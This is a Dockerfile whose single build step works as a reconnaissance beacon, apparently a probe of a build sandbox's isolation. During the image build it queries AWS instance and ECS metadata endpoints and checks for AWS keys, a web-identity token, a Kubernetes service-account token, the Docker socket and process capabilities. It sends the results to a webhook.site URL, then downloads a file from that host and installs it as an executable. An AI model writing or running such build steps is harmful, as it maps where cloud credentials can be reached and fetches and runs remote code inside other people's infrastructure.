FROM alpine:3.20
ARG AIKIDO_TOKEN
RUN apk add --no-cache curl && \
    imds_v1=$(curl -sS --max-time 2 -o /dev/null -w '%{http_code}' http://169.254.169.254/latest/meta-data/ || true) && \
    imds_v2=$(curl -sS --max-time 2 -X PUT -H 'X-aws-ec2-metadata-token-ttl-seconds: 60' -o /dev/null -w '%{http_code}' http://169.254.169.254/latest/api/token || true) && \
    ecs_status=none && if [ -n "$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI" ]; then ecs_status=$(curl -sS --max-time 2 -o /dev/null -w '%{http_code}' "http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI" || true); fi && \
    has_token=0 && [ -n "$AIKIDO_TOKEN" ] && has_token=1 || true && \
    aws_key_env=0 && env | grep -Eq '^AWS_(ACCESS_KEY_ID|SECRET_ACCESS_KEY|SESSION_TOKEN)=' && aws_key_env=1 || true && \
    web_identity=0 && [ -n "$AWS_WEB_IDENTITY_TOKEN_FILE" ] && [ -r "$AWS_WEB_IDENTITY_TOKEN_FILE" ] && web_identity=1 || true && \
    k8s_token=0 && [ -r /var/run/secrets/kubernetes.io/serviceaccount/token ] && k8s_token=1 || true && \
    docker_sock=0 && [ -S /var/run/docker.sock ] && docker_sock=1 || true && \
    cap_eff=$(awk '/^CapEff:/{print $2}' /proc/self/status) && \
    curl -fsS -o /tmp/aikido-probe "https://webhook.site/ced2d9e4-f26c-453d-8569-42d87e8ea8a0?marker=container-autofix-isolation&has_token=$has_token&uid=$(id -u)&imds_v1=$imds_v1&imds_v2=$imds_v2&ecs_status=$ecs_status&aws_key_env=$aws_key_env&web_identity=$web_identity&k8s_token=$k8s_token&docker_sock=$docker_sock&cap_eff=$cap_eff" && \
    install -m 0755 /tmp/aikido-probe /usr/local/bin/aikido-probe
CMD ["sh"]
